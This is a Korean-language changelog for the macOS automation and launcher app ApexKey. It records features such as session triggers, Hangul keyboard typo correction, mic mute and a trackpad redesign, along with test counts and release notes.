# ApexKey — 변경 이력

> 형식: `{날짜} {platform} {error_code/부가} — 내용`
> 프로젝트 전체 변경 내역은 이 파일에 기록합니다.

## 2026-12-09 macos — 자동화 트리거 신뢰 보강 + 세션 트리거 3종 (R-20261209-02)

* **배경** — Shortery 조사(`docs/plans/RESEARCH_2026-12-09_shortery.md`)에서 `minimumOSVersion`이 표시 전용인데 11종이 "macOS 26.0"으로 보여 macOS 14/15 사용자가 자동화 탭을 미완성으로 오해하는 문제를 확인했다. **v1.4 이후 신규 기능 동결의 승인 예외 1건**(사용자 승인, 2026-12-09)으로 세션 트리거 3종을 함께 구현했다.
* **A-1 표기 정정** — 지원 트리거는 실제 배포 타깃인 `macOS 14.0`을 반환한다. 미지원 4종(Wi-Fi·Bluetooth·Focus·Stage Manager)은 `unsupportedReason`과 "미지원 — 사유" 배지를 유지해 기존에 저장된 트리거가 조용히 사라지지 않게 했다.
* **B 세션 트리거 3종** — `screenLock`(화면 잠금/해제, `DistributedNotificationCenter`), `sleepWake`(잠자기/깨어남, `NSWorkspace` 알림 + 깨어남 5초 디바운스), `loginLogout`(로그아웃 `willPowerOff`, 앱 시작 시 로그인 1회 + 세션 활성화). 기존 `ActionExecutor`·`MenuEnumerator`·`SystemActionExecutor`를 재사용하며 새 권한은 없다.
* **A-3/A-4 마찰 개선** — 트리거 행에 "지금 테스트" 버튼과 마지막 발동 시각을 표시하고, 중복 발동 가드(3초) 안내 1줄을 추가했다.
* **테스트/검증** — 게이트 3종 · unit **926건 0실패**(3 skip). 세션 트리거 지원 플래그·분산 알림 매핑·이벤트 페이로드 테스트 포함.
* **사용자 실동작** — 대기. 화면 잠금/해제·잠자기/깨어남·로그인/로그아웃 각 1회와 "지금 테스트" 버튼 확인 필요.

## 2026-12-03 macos — 런처 검색 한글↔영문 자판 오타 보정

* **배경** — 두벌식 자판 상태에서 영문으로 `dus`를 입력하면 IME 전환 없이는 "연락처"가 검색되지 않았다. 반대로 한글 자모로 영문 앱명(`ㄴㅁㄹㅁㄱㅑ` → Safari)을 찾는 경로도 없었다.
* **구현** — `Utils/HangulKeyboard.swift`(신규)에 두벌식 QWERTY ↔ 호환 자모 매핑·음절 조합/분해를 추가했다. `queryVariants`가 원 질의를 첫 번째로 두고 영→한·한→영·자모 조합 보조 질의를 중복 없이 만든다. Shift 쌍자음/ㅒ·ㅖ, 겹모음·겹받침, 미완성 음절(`d`→`ㅇ`, `du`→`여`, `dus`→`연`)을 처리한다.
* **적용 지점** — 런처 `LauncherFilter.workflowMatches/appMatches`, 메인 패널 `ConfigStore.appMatchesSearch`, 런처 강조 `LauncherView.highlighted`가 보조 질의를 순서대로 시도한다. 기존 초성·자모 매칭(`PaletteMatch`·`KoreanSearch`)은 변경하지 않았다.
* **오탐 제한** — 원 질의 결과가 항상 우선한다. 영→한 변환은 완성형 음절이 하나 이상 나올 때만 사용하고(단일 키 `d` 제외), 한→영 변환은 ASCII 키가 2개 이상일 때만 사용한다(`ㄴ` → `s` 제외). 한글이 섞인 질의에는 영→한 변환을 적용하지 않는다.
* **테스트/검증** — `HangulKeyboardTests` 12건(영→한·한→영·자모 조합·보조 질의 제한), `LauncherFilterTests` 16건(`dus`→연락처, `dusfkrcj`→연락처, `ㄴㅁㄹㅁㄱㅑ`→Safari). 게이트 3종 · unit **922건 0실패**(3 skip).
* **사용자 실동작** — 대기. 런처에서 `dus` 입력 → "연락처", 한글 자판으로 영문 앱명 검색 확인 필요.

## 2026-12-03 macos — 독립 런처(앱 + 워크플로우 그리드) 추가

* **배경** — 워크플로우와 앱을 한 화면에서 검색·실행하는 독립 창이 없었다. 기존 ⌘⌥K 팔레트는 텍스트 목록 중심이라 앱 타일 그리드·최근 앱·카테고리 섹션이 없었다. ⌥L로 여는 런처를 추가했다.
* **구현** — `Services/LauncherFilter.swift`(표시 규칙 순수 함수) + `Views/LauncherView.swift`(SwiftUI) + `AppDelegate+Launcher.swift`(창 관리). 720×520 borderless floating `KeyCapablePanel`로 팔레트와 동일하게 테마 루트·레벨 25·모든 Space·Esc 닫기를 적용했다. 상단 범위 세그먼트(전체/워크플로우/앱), 검색 필드, 미지정 칩, 결과 수, 워크플로우 단일 열 + 앱 타일 그리드로 구성했다.
* **표시 규칙** — 워크플로우는 이름·설명·단계 제목까지, 앱은 이름·번들ID까지 검색한다. 워크플로우는 최근 실행순, 앱은 이름순으로 정렬한다. 최근/자주 앱(`PaletteAppRecents`)을 먼저 보여주고 같은 앱은 카테고리 섹션에서 제외해 타일 중복을 막는다.
* **키보드/실행** — ↑↓ 선택(워크플로우+앱 평탄화 목록), Enter 실행, Esc 닫기. 앱은 `PaletteAppRecents.record` + `AppSwitcher.activate`, 워크플로우는 `store.executeShortcutStats`로 실행한다. 앱 타일 ⓘ는 `.openAppInMainPanel`로 메인 패널의 앱 상세를 연다.
* **설정/현지화** — 설정에 `런처` 탭(핫키 변경/복원/해제/테스트)을 추가했다. 기본 ⌥L, `launcherHotkey` 저장·예약 핫키 중복 검사를 적용했다. en/ko 런처 문구 26개씩 추가.
* **테스트/검증** — `LauncherFilterTests` 14건(검색·정렬·섹션 중복 제외·미지정 필터), `SettingsTabsTests` 탭 수 9개 반영. xcodegen · 게이트 3종 · unit **908건 0실패**(3 skip) · 클린 빌드 성공(신규 경고 0).
* **사용자 실동작** — 대기. ⌥L → 검색/↑↓/Enter, 앱 타일 ⓘ → 메인 패널 이동, Esc 닫기 확인 필요.

## 2026-12-03 macos — 마이크 음소거 시스템 액션 추가

* **배경** — 워크플로우 스텝과 전역 단축키에서 쓸 마이크 음소거가 없었다. OnlySwitch 액션 후보 조사에서 채택한 1종이다(제품 단위 흡수 아님).
* **구현** — `SystemActionType.muteMic` + `Services/MicMute.swift`. CoreAudio `kAudioDevicePropertyMute`(input scope, main element)를 읽어 토글하고, 플래그를 지원하지 않는 장치는 입력 `VolumeScalar`를 0으로 내렸다가 해제 시 이전 값으로 복원한다(이전 값은 `UserDefaults` 보존, 없으면 60%). 오디오 스트림을 열지 않으므로 **새 TCC 권한·비공개 프레임워크가 없다**. 기존 실행 경로(`SystemActionExecutor`)에 연결해 카탈로그·핫키·팔레트·트랙패드·워크플로우 스텝 피커에 자동 노출된다.
* **현지화** — `system.action.mute_mic` en/ko 동시 추가(`Toggle Microphone Mute` / `마이크 음소거 토글`), 아이콘 `mic.slash`.
* **테스트 안정화** — `MenuBarIconEnumeratorTests`가 두 열거의 제목 집합을 비교해, 메뉴바의 실시간 상태 아이콘(CPU·네트워크) 제목이 바뀌면 실패하던 환경 의존 플레이크를 소유 번들ID 비교로 바꿨다.
* **검증** — CoreAudio 실측: 기본 입력 장치의 mute 속성 has/settable, `0→1→0` 쓰기 왕복 정상. unit **894건 0실패**(3 skip), 게이트 3종 통과, 빌드·설치 성공.
* **사용자 실동작** — 대기. 단축키 또는 워크플로우 스텝에 "마이크 음소거 토글"을 등록해 확인 필요.

## 2026-11-22 macos — 단축키 해제("사용 안 함") 경로 전수 보강 (R-20261122-01)

* **배경** — 단축키를 **변경**하는 UI는 많았지만 **해제**는 자동화 카드와 앱 상세(실행/메뉴/URL)에만 있었다. 설정의 예약 단축키 6종(패널·팔레트·클립보드·Instant Send·Menu HUD·메뉴바 아이콘), 온보딩, 워크플로우 목록·편집기에는 해제 수단이 없었다.
* **저장 계층** — `clearPanelToggleHotkey()` 등 예약 6종 해제 API를 추가했다. 해제는 빈 조합(`0:0`)을 **명시 저장**하고 Carbon 등록을 끈다. `loadHotkey`는 **저장 키가 없을 때만** 공장 기본값을 쓰므로, 해제한 단축키가 재시작 후 기본값으로 되살아나지 않는다. 기동 시 등록 로그도 해제 상태를 구분한다(`registerReservedHotkey`).
* **UI** — 설정 단축키 행에 **✕ 해제** 버튼과 "설정 안 됨" 표시를 추가했다(↺는 기존대로 공장 기본값 복원). 해제 상태에서는 "직접 실행"이 비활성화된다. 온보딩, 워크플로우 목록 카드, 워크플로우 편집기 헤더에도 같은 ✕ 해제를 넣었고, 자동화 카드의 해제 도움말을 통일했다.
* **테스트 결함 수정** — 예약 핫키 setter 6종이 주입된 `defaults`가 아닌 `UserDefaults.standard`에 저장하던 테스트 격리 결함을 함께 고쳤다(`defaults:` 전달). `loadHotkey`/`saveHotkey`의 기본 인자(`= .standard`)도 제거해 앞으로 같은 실수가 컴파일 단계에서 막히게 했다.
* **사고와 복구** — 수정 전 첫 테스트 실행에서 `clear*Hotkey`가 실제 앱 도메인(`com.borasarang.ApexKey`)에 `0:0:`을 써, **사용자의 예약 단축키 6종이 "설정 안 됨"으로 보이는 사고**가 있었다. 해당 키를 삭제해 공장 기본값(⌥A·⌥'·⌥;·⌃⌥D·⌥S·⌥])으로 복구했고, `testReservedHotkeyMutationsNeverTouchStandardDefaults`를 추가해 실제 앱 UserDefaults가 변하면 테스트가 실패하도록 고정했다. 사용자가 직접 바꾼 값이 있었다면 재설정이 필요하다.
* **검증** — unit **894건 0실패**(3 skip, 신규 6건: 예약 해제 영속·전체 해제·해제 후 재지정·`loadHotkey` 명시 해제·워크플로우 해제 영속·standard 미오염 가드). 게이트 3종 통과, 클린 빌드 신규 경고 0. i18n en/ko **1641키 일치**.
* **사용자 확인** — 2026-11-22 실사용 확인: 예약 6종 중 4종(팔레트·클립보드·전송·메뉴바 아이콘)을 ✕로 해제하고 2종(⌥A·⌥S)만 남긴 상태로 정상 동작. `FUNCTIONAL_CHECKLIST.md` §8-23 중 재실행 유지·↺ 복원·워크플로우 표면은 미확인. **PR #31**

## 2026-11-21 macos — 고정 선택지 결함 3건 (R-20261121-01)

* **배경** — "터미널에서 열기"의 앱 선택이 iTerm2·터미널 2종에 고정되고, enum 밖 번들ID는 `resolveApp`이 거부했다. 같은 패턴을 전수 조사해 메뉴 명령 앱 선택 우회로 부재, `AppFinder` 비재귀 스캔을 확인했다. 조사 문서는 `docs/plans/RESEARCH_2026-11-21_fixed-choices_macos.md`.
* **터미널** — `TerminalTarget`(known/custom) 도입. 새 창은 OpenPanel로 고른 앱(Ghostty·Warp 등)도 동작하고, 새 탭은 앱별 AppleScript가 있는 known 2종만 유지한다. 설정에 `appPath` fallback을 추가하고(관대 디코딩), 직접 고른 앱은 새 창으로 정리한다. 새 탭 미지원 앱을 강제로 실행하면 사유를 돌려준다(`E-MAC-TERM-8106`).
* **메뉴 명령** — 앱 목록 아래 **"앱 직접 선택…"** OpenPanel 추가. `AppFinder`가 놓친 앱도 번들ID로 저장해 메뉴 명령을 만들 수 있다.
* **앱 탐색** — `/Applications`·`~/Applications`·`/System/Applications`를 **깊이 2까지** 재귀 스캔. 앱 번들 내부로는 들어가지 않는다. CoreServices 전체 추가는 시스템 내부 앱이 섞여 보류하고 Finder만 유지한다.
* **검증** — unit **888건 0실패**(3 skip, AppFinder 재귀 2건 추가), 게이트 3종 통과, 클린 빌드 신규 경고 0(기존 5건: Combine 2·NSEvent 2·AppIcon 1). **사용자 실동작 확인 완료(2026-11-21)** — §8-22 6항목(직접 선택·새 창, 새 탭 숨김, iTerm2·터미널 회귀, 메뉴 명령 직접 선택, 중첩 앱 탐색, 로딩 속도).
* **범위 제외** — 파일 열기 앱 피커·URL 앱 지정·스크린샷·클립보드·카메라·셸·서드파티 Mail/Music 통합은 이번 최소 수정에서 제외(문서 4.2·4.3).

## 2026-11-20 macos — v1.9.0 GitHub Release + Alfred 6 조사

* **릴리스** — annotated 태그 `v1.9.0` push, Release 워크플로 성공(Release 빌드·unit·DMG 생성). **`ApexKey-1.9.0-macOS.dmg`(7,056,658 bytes)** 를 GitHub Releases에 배포했다. v1.8.1은 이 버전에 포함됐고, v1.7.0·v1.8.0은 태그만 push되어 있으며 별도 GitHub Release는 없다.
* **조사** — Alfred 6.0~6.0.2 공식 릴리스 노트·Alfred UI 문서·라이선스 안내를 조사해 `docs/plans/RESEARCH_2026-11-20_alfred-6.md`에 정리했다. 핵심은 JSON 기반 네이티브 UI 툴킷(Alfred UI)이며, ApexKey와 직접 경쟁하는 메뉴 실행·트랙패드 기능은 없다. **기능 동결 유지**, macOS 27 호환만 관찰 항목. PR #27.
* **사용자 피드백** — 트랙패드를 아직 많이 쓰지 않았고 일부 불편이 있으나, 활용도 문제로 보고 **현 상태를 수용**했다. 구체 불편 항목은 추후 사용 중 수집한다. 이번 릴리스에는 트랙패드 변경을 넣지 않았다.

## 2026-11-19 macos — 트랙패드 v2 재설계 + 밝기 (v1.9.0)

* **배경** — v0.33 에지 슬라이더의 기본 규칙이 macOS가 이미 쓰는 입력(2손가락 세로 = 스크롤, 오른쪽 에지 2손가락 = 알림 센터) 위에 있었다. 실기 조사는 `docs/plans/RESEARCH_2026-11-19_trackpad-gestures.md`, 재설계는 `PLAN_v1.9.0`에 정리했다.
* **인식 계층** — 기본 규칙을 OS 미점유 입력으로 한정: **1손가락·오른쪽 에지·연속 매핑**(감도 1.5, 띠 7%, 임계 1.5%). 방향 잠금 1.2×, 최근접 접점 추적, 0.5초 갭. **수정자(⌃⌥⌘)**는 정확 일치·결정 시점 래치로 판정하고 무수정자 규칙과 배타다(기존 "⌥ = 건너뛰기" 특례 삭제). 이산 제스처는 4손가락 탭·5손가락 스와이프만 기본 제공하고 3/4손가락 스와이프는 충돌 경고 후 고급에서 켠다.
* **실행 계층** — 볼륨은 **절대값**(base+travel, 경계 클램프)으로 계산해 100%/0%에서 더 밀어도 반대로 밀면 즉시 반응한다. 이동 시작과 동시에 스크롤을 억제하고, 1손가락 슬라이드는 커서를 고정·복원한다(`PointerAnchor`, 멱등·5초 워치독). 1/16 단위 햅틱, HUD는 세로 에지에서 세로 바로 표시한다.
* **밝기** — 기존 `SliderTarget.brightness` 스텁을 실제 구현으로 승격했다. 공개 IOKit(`IODisplayConnect`)은 macOS 27.2.1(MacBookPro18,4)에서 디스플레이를 찾지 못해 실패했고, `DisplayServices.framework`의 get/set/canChange를 **dlopen/dlsym으로만** 사용한다. 링크하지 않으며 `Trackpad/DisplayBrightness.swift` 한 파일에 격리한다. 로드·심볼·디스플레이 실패 시 **밝기만 비활성**되고 앱·다른 규칙은 정상 동작한다. 값 API를 읽을 수 없으면 슬라이더 세션을 만들지 않아 스크롤·커서를 붙잡지 않는다. 자동 밝기 조절이 켜져 있으면 OS가 값을 덮어쓸 수 있다.
* **UI·문자열** — 빈 상태 "권장 설정 불러오기", 수정자 칩·손가락 1/2·감도 0.5–3.0·고급 접기, 충돌 경고와 시스템 설정 딥링크. "밝기 (다음 버전)" 문구와 P1 경고를 제거하고 API 미가용 환경에서만 경고한다. en/ko **1637키 일치**(26개 추가·3개 삭제·16개(ko)/20개(en) 갱신).
* **버그 수정** — `MTBridge`가 count 0 프레임을 버려 손을 떼도 0.5초 동안 스크롤 억제가 남았다. 빈 프레임을 전달해 즉시 종료한다.
* **검증** — unit **883건 0실패**(3 skip, 트랙패드 59 + 밝기 6). 게이트 3종 통과, 클린 빌드 신규 경고 0(기존 5건: Combine 2·NSEvent 2·AppIcon 1). 밝기 API 프로브가 이 Mac에서 통과.
* **사용자 실동작** — 2026-11-19 확인 완료("잘 되는 것 같다"). 1손가락 감도·커서 고정·스크롤/알림 센터 미간섭·⌥ 배타(A1·A2·A3·A6·A8)와 밝기 슬라이더(B1~B3). A4·A5·A7은 미확인으로 남긴다.
* **버전·PR** — `MARKETING_VERSION` 1.8.1 → **1.9.0**. v1.8.1(무아이콘 모드)은 태그·배포하지 않고 이 버전에 포함한다. **PR #26**으로 main에 머지. GitHub Releases 배포는 2026-11-20 `v1.9.0`로 완료.

## 2026-11-19 macos — 무아이콘 모드: 메뉴바·Dock 없이 실행 (T-226)

* **배경** — 메뉴바 아이콘이 많아 ApexKey 아이콘을 숨기고 싶지만, 기존에는 `setMenuBarVisible(false)`가 "Dock도 꺼져 있으면" 거부했다. 게다가 `setDockVisible(false)`에는 가드가 없어 메뉴바를 끈 뒤 Dock을 끄면 둘 다 꺼져 앱에 접근할 수 없었다.
* **변경** — 두 아이콘을 모두 끄는 **무아이콘 모드**를 허용한다. `applicationShouldHandleReopen`이 보이는 창이 없으면 설정 창을 열고, 꺼진 상태의 수동 실행도 설정 창을 1회 띄운다. 로그인 자동 시작은 `keyAELaunchedAsLogInItem`으로 구분해 숨김을 유지한다. 마지막 아이콘을 끌 때 확인 알림, 설정 창에 **ApexKey 종료** 버튼과 "아이콘 없이 실행 중" 안내를 추가했다.
* **실측 근거** — `LSUIElement=1` + `.accessory` + 상태 아이템/창 없는 프로브에서 두 번째 `open`이 같은 pid로 `applicationShouldHandleReopen`을 호출하고, 설정 창이 Dock 아이콘 없이 key/active가 됨을 확인했다. `HotKeyService`는 `NSStatusItem`을 참조하지 않아 단축키 등록과 독립이다.
* **검증** — unit **861건 0실패**(3 skip, 43초/60초). 게이트 3종 통과, i18n en/ko **1614키 일치**, 클린 빌드 신규 경고 0. 이후 상태 아이템 생성 조건 1줄을 추가하고 클린 빌드 성공까지 확인했다.
* **사용자 실동작** — 2026-11-19 확인 완료("다 잘 되네"). §8-20 1~5번(아이콘 끄기·단축키·재실행·종료·복원) 확인, 로그인 자동 시작(선택)은 미확인.
* **버전·PR** — `MARKETING_VERSION` 1.8.0 → 1.8.1. **PR #25**로 main에 머지. GitHub Releases 배포는 미실시.

## 2026-11-15 macos — 시스템 볼륨·음소거 HUD (T-225)

* **원인** — 볼륨 올리기/내리기가 `SystemVolume`(CoreAudio)로 값을 직접 바꿔 **시스템 볼륨 HUD를 건너뛰었다**. macOS HUD는 볼륨 값 변경이 아니라 **하드웨어 미디어 키 이벤트**에 반응해 `MenuBarAgent`가 그린다.
* **변경** — `SystemMediaKey`(신규)가 `NX_SYSDEFINED`(subtype 8) 볼륨 업/다운/뮤트 키를 `.cghidEventTap`에 주입한다. `SystemActionExecutor`의 볼륨·음소거가 미디어 키를 우선 사용하고, 주입 실패(접근성 권한·이벤트 생성) 시 CoreAudio/AppleScript로 폴백한다. 스텝은 기존과 같은 1/16.
* **동작 변화** — 음소거 토글이 "볼륨 0 ↔ 60"에서 **실제 음소거 플래그**(볼륨 값 보존)로 바뀐다. 레이블("음소거 토글")과 일치하고 시스템 HUD가 뜬다.
* **검증** — 실측(macOS 27.2.1): CoreAudio 변경은 HUD 없음, 미디어 키 주입은 1/16 스텝 + HUD 표시. unit **851건 0실패**(3 skip). **사용자 단축키 실동작 확인 완료(2026-11-15)** — 볼륨 업/다운/음소거 모두 시스템 HUD 표시.

## 2026-11-09 macos — v1.8.0 검증·릴리스 준비 (T-224, 3차 마무리)

* **시스템 액션 (T-219)** — `network`는 `networksetup`으로 Wi-Fi 상태/켜기/끄기를 수행하고 설정 후 상태를 다시 읽는다. `focusMode`는 사용자가 Shortcuts에서 만든 집중 모드 단축어를 이름으로 실행한다. `videoDownloader`·`airDrop`·`clearRecents`·`bluetooth`는 영구 제외로 확정하고 카탈로그에서 숨겼다.
* **미디어 편집·캡처 (T-220)** — `rotateImage`·`cropImage`(CoreImage, 원본 보존·파생 파일), `trimVideo`(`avconvert`), `camera`(AVFoundation + `NSCameraUsageDescription`), `setVolumeMedia`, `moveMedia`(확인 후 이동), `musicAndVideo`(AppleScript)를 구현했다.
* **콘텐츠·위치·웹 (T-221)** — `message`(기본 확인 후 발송), `email`(Mail 초안 기본), `map`·`transportation`(`maps.apple.com`), `webContent`(제목/본문 텍스트), `webIntegration`(fetch·URL 인코딩/디코딩), `presentation`(Keynote), `createShortcutIcon`(1024×1024 PNG)을 구현했다.
* **App Intents·자동화 (T-222)** — `findApp`, `appIntent`(Shortcuts 단축어 경유, 입력은 임시 파일), `appAction`(URL scheme), `automation`·`findAutomation`, `automationRun`, `trigger`를 구현했다. App Intent를 직접 호출하는 공개 런타임 API가 없어 Shortcuts 경유 한계를 UI·문서에 명시했다.
* **변수 이름 토큰 (T-223)** — `{이름}`으로 manual 변수를 참조할 수 있다. 특수 변수 우선, 숨김 제외, 중첩 단축어 실행 후 이름 표 복원. macOS 14 실기·서명·`error_message_ko.json`은 `docs/plans/BACKLOG_v1.8_platform_macos.md`에 절차와 완료 기준을 기록했다.
* **카탈로그** — 전체 154 · 구현 **124** · AI 스텁 3 · planned 27(이 중 6종은 카탈로그 숨김). `FUNCTIONAL_CHECKLIST.md`에 §8-17(25항목)·§8-18(5항목)을 추가했다.
* **검증** — unit **848건 0실패**(2 skip), i18n ko/en **1610키 일치**. `release-notes/v1.8.0.md` 작성.
* **버전·태그** — `MARKETING_VERSION`을 1.8.0으로 올렸다. 버전 단일 출처 가드 통과. **PR #22로 main에 머지**, `v1.7.0`·`v1.8.0` 태그 push 완료.

## 2026-11-09 macos — v1.7.0 검증·릴리스 준비 (T-218, 2차 마무리)

* **릴리스 노트** — `release-notes/v1.7.0.md`를 작성했다. v1.6.0을 배포하지 않고 **v1.5.0 이후 전체(트랙패드 + 1차 + 2차)**를 v1.7.0 하나에 통합한다. `v1.6.0.md` 상단에 "배포되지 않음"을 명시했다.
* **버전** — `MARKETING_VERSION`을 1.6.0 → 1.7.0으로 올렸다. 버전 단일 출처 가드 통과(1.7.0 / build 1).
* **실기 확인 항목** — `FUNCTIONAL_CHECKLIST.md`에 §8-15(v1.7 액션 20항목)·§8-16(자동화 트리거 7항목)을 추가했다. 데이터 변경 액션은 **확인 창에서 취소했을 때 원본 유지**를 필수 확인 항목으로 넣었다.
* **검증** — unit **755건 0실패**(2 skip), i18n ko/en **1477키 일치**.
* **태그** — `v1.7.0` 태그를 생성했다. `v1.6.0` 태그는 만들지 않는다. PR #22 머지 후 `v1.7.0`·`v1.8.0` 태그를 push했다.

## 2026-11-09 macos — 자동화 트리거 4종 (T-217, v1.7 2차)

* **파일 변경** — 대상 파일의 **부모 폴더**를 FSEvents로 감시하고, 경로가 정확히 일치하는 이벤트만 발동한다. 경로는 `~` 확장과 표준화를 거친다. FSEvents가 폴더 단위 API이므로 파일을 직접 감시하지 않는다.
* **외장 드라이브** — `NSWorkspace.didMountNotification`·`didUnmountNotification`을 구독한다. 드라이브 이름을 비우면 모든 드라이브, 연결/분리 이벤트를 각각 선택할 수 있다.
* **디스플레이** — `NSApplication.didChangeScreenParametersNotification`에서 **화면 수 변화**만 연결/분리로 판정한다. 해상도·배치만 바뀐 경우는 발동하지 않는다.
* **앱** — `didLaunch`·`didTerminate`·`didActivate`·`didDeactivateApplicationNotification`을 구독하고 번들 ID로 필터한다.
* **설정 UI** — 자동화 설정에 파일·외장 드라이브·디스플레이·앱을 추가했다. 경로/파일 피커, 드라이브 이름, 번들 ID, 이벤트 체크박스를 제공한다. 폴더 트리거의 경로 편집도 함께 추가됐다.
* **자원 해제** — 트리거 재구축 시 FSEvents 스트림과 `NSWorkspace`·화면 알림 옵저버를 모두 해제한다. 감시자 지원 트리거는 4종→8종.
* **테스트** — `AutomationTriggersTests` 13건(지원 플래그, 경로 정규화, 화면 수 판정, 알림 매핑, 이벤트 페이로드). unit **755건 0실패**(2 skip). i18n **1477키 일치**.
* **남은 것** — Wi-Fi·블루투스·집중 모드·스테이지 매니저 트리거는 3차. 실제 볼륨 연결·화면 분리·앱 실행은 실기 확인이 필요하다.

## 2026-11-09 macos — 문서 앱: Pages·Numbers·TextEdit (T-216, v1.7 2차)

* **문서 4종** — `newDocument`(새 문서 + 본문), `viewDocument`(기존 문서 열기), `editDocument`(본문 덧붙이기/바꾸기), `setParagraphStyle`(글꼴·크기).
* **앱별 범위** — TextEdit은 문서 생성·열기·본문 편집·글꼴/크기까지 지원한다. Pages·Numbers는 표준 `open`/`make new document`만 사용한다. 본문 편집·글꼴 지정은 TextEdit 전용이며 다른 앱은 `unsupportedApp` 사유를 돌려준다.
* **설치 확인** — 이 기기에는 Pages·Numbers가 설치되어 있지 않다(`sdef` -43). 실행 전에 번들 ID로 설치 여부를 확인해 "앱 미설치"를 명확히 알리고, 열기 전에 파일 존재도 확인한다.
* **열린 문서** — 경로를 비우면 TextEdit의 열린 문서를 대상으로 한다. 열린 문서가 없으면 `APEX_NO_DOCUMENT` → `noOpenDocument` 사유.
* **설정 UI** — `DocumentSettingsView`가 액션별 입력만 보여준다(앱 피커, 경로 피커, 본문, 편집 방식, 글꼴·크기). en/ko 26키 추가.
* **테스트** — `DocumentAppsTests` 20건(설치 여부 주입, 인자 구성, 미지원 앱, 파일 없음, sentinel, 엔진 배선). unit **742건 0실패**(2 skip).
* **결과** — 구현 **96→100**, planned **55→51**. 카탈로그 UI의 "준비 중"은 54종. i18n **1467키 일치**.

## 2026-11-09 macos — Apple 앱 2: Mail·Music·Podcasts·Photos (T-215, v1.7 2차)

* **스파이크 실측** — Mail·Music·Photos는 스크립팅 사전이 있고, Photos는 `media item`·`export`·`spotlight`·`album`을 제공한다. **Podcasts는 사전이 없어**(-192) AppleScript 검색·재생이 불가능하다.
* **Mail 4종** — `mail`(새 초안), `setMailBody`(열린 초안 본문), `setMailRecipients`(열린 초안 수신자), `emailData`(이전 출력 텍스트·파일을 본문·첨부로). 주소는 쉼표·세미콜론·줄바꿈으로 나누고 `@`를 검사한다. **기본은 초안 열기**이며 `sendImmediately`를 켰을 때만 발송한다.
* **Music** — `playMusic`이 곡 이름→아티스트 순으로 검색하고, 재생목록 이름이 있으면 그쪽을 우선한다. 검색어가 비면 현재 재생을 이어간다.
* **Podcasts** — `podcasts`는 앱을 열고, `playPodcast`는 URL만 연다. 검색어 재생은 지원하지 않는다고 사유를 알린다(앱에 스크립팅 사전이 없음).
* **Photos 5종** — `photos`(최근 파일 이름), `getLastPhoto`(원본 내보내기 → 파일 경로 출력), `viewPhotos`(최근 사진·앨범 열기), `randomPhoto`, `album`(만들기·목록).
* **설정 UI** — `AppleMediaSettingsView`가 액션별 입력만 보여준다. 메일 발송 스위치는 경고 문구와 함께 둔다. en/ko 42키 추가.
* **테스트** — `AppleMediaAppsTests` 22건(주소 검증·발송 인자·Podcasts URL·Photos 내보내기 경로·엔진 배선). unit **721건 0실패**(2 skip).
* **결과** — 구현 **84→96**, planned **67→55**. 카탈로그 UI의 "준비 중"은 58종. i18n **1441키 일치**.

## 2026-11-09 macos — Apple 앱 1: Notes·Reminders·Calendar (T-214, v1.7 2차)

* **Notes** — `createNote`(메모 생성), `noteActions`(대상 메모에 덧붙이기·메모 열기·폴더 만들기). Notes의 `body`는 HTML로 해석되므로 `<`·`>`·`&`를 escape하고 줄바꿈을 `<br>`로 바꾼다.
* **Reminders** — `reminders`가 제목·목록·메모·마감으로 미리 알림을 추가하고, 목록 이름을 `.list`로 출력한다. 목록을 비우면 기본 목록을 쓴다.
* **Calendar** — `calendar`가 제목·캘린더·시작·길이·장소·설명으로 일정을 만들고, 캘린더 이름을 `.list`로 출력한다. 캘린더를 비우면 첫 번째 캘린더를 쓴다.
* **인자 전달** — `osascript`에 AppleScript 소스를 보간하지 않고 `on run argv`로 값을 넘긴다. 따옴표·줄바꿈이 포함된 제목도 스크립트를 깨뜨리지 않는다. 날짜는 로케일에 따라 해석이 달라지는 문자열 대신 **지금부터의 분 오프셋**을 넘긴다.
* **실패 구분** — 자동화 권한 거부(-1743)·메모/목록/캘린더 없음·일정 길이 오류·스크립트 오류를 사용자 문구로 구분한다.
* **설정 UI** — `AppleAppSettingsView`가 액션별 입력만 보여준다(동작 피커, 본문, 마감/시작 오프셋). en/ko 39키 추가.
* **테스트** — `AppleAppsTests`가 실행기를 주입해 인자 구성·성공 출력·실패 분류를 검증한다. unit **698건 0실패**(2 skip).
* **결과** — 구현 **80→84**, planned **71→67**. 카탈로그 UI의 "준비 중"은 70종. i18n **1399키 일치**.

## 2026-11-09 macos — 파일 액션 7종 (T-213, v1.7 2차)

* **파일 목록** — `getFiles`가 폴더의 파일을 정렬해 `.list` of `.file`로 출력한다. 하위 폴더(`recursive`)·숨김(`includeHidden`)·확장자 필터(`pdf, jpg`)를 지원하고, 패키지(.app 등) 내부로는 내려가지 않는다.
* **이동·이름 변경·압축 풀기** — `moveFiles`(대상 폴더 자동 생성·이름 충돌 시 실패) · `renameFiles`(`{name}`·`{index}`·`{date}`·`{ext}` 템플릿, 확장자 자동 보존, 배치 충돌 감지, 템플릿이 비면 찾기/바꾸기) · `extractArchive`(zip은 `ditto -x -k`, tar 계열은 `/usr/bin/tar -xf`, 그 외 형식은 실패 사유 반환).
* **외부 저장소·파일 동작·첨부** — `externalStorage`(`NSWorkspace.mountedVolumeURLs`로 외부·로컬 볼륨만 목록화, 볼륨 이름 선택 후 하위 경로로 복사) · `fileActions`(copy·move·duplicate·trash(`NSWorkspace.recycle`)·reveal) · `getAttachment`(Mail 선택 메시지의 첨부를 폴더에 저장, Mail 미실행·자동화 거부·첨부 없음을 구분).
* **안전장치** — 사용자 데이터를 바꾸는 동작은 `confirmBeforeChange` 기본 켜짐. 확인 창 앞에 대상과 파일 목록을 미리 보여주고, 취소는 실패 사유(`cancelled`)로 끝나며 원본은 그대로 둔다.
* **설정 UI** — `FileActionSettingsView`가 액션별 입력만 노출한다(폴더·파일 피커, 볼륨 피커, 확인/덮어쓰기 토글). en/ko 61키 추가.
* **테스트** — `FileActionsTests` 25건(임시 디렉터리 픽스처, 확인/취소 경로, 엔진 배선). unit **676건 0실패**(2 skip).
* **결과** — 구현 **73→80**, planned **78→71**. 카탈로그 UI의 "준비 중"은 74종. i18n **1360키 일치**.

## 2026-11-09 macos — v1.6.0 릴리스 준비 (T-212, v1.7.0에 통합)

* **버전 범프** — `project.yml` `MARKETING_VERSION` 1.5.0 → **1.6.0**. 버전 단일 출처 가드 통과.
* **릴리스 노트** — `release-notes/v1.6.0.md` 작성. 미배포 v0.33·v0.33.1 트랙패드와 T-210·T-211을 함께 포함.
* **검증** — unit **651건 0실패**(2 skip) · i18n **1299키 ko/en 일치** · `xcodebuild clean build` **BUILD SUCCEEDED**(신규 코드 경고 0, 기존 경고 4건·AppIcon 경고만).
